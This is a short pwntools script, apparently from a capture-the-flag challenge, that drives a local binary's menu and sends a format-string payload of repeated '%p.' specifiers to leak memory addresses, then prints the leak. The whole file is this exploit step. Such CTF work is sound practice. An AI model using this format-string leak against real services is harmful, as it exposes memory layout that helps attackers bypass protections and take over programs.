from pwn import *
context.log_level='debug'
context.arch='amd64'
io=process(['./pwn'],cwd='/home/zerotwo/isctf_pwn/show_me')
io.recvuntil(b'> ')
io.sendline(b'1')
io.recvuntil(b'> ')
io.sendline(b'512')
io.recvuntil(b'> ')
io.send(b'%p.'*60)
io.recvuntil(b'OK!',timeout=5)
io.recvuntil(b'> ',timeout=5)
io.sendline(b'3')
io.recvuntil(b'> ',timeout=5)
io.sendline(b'0')
data=io.recvuntil(b'OK!',timeout=5)
print("LEAK>>>",data)
io.close()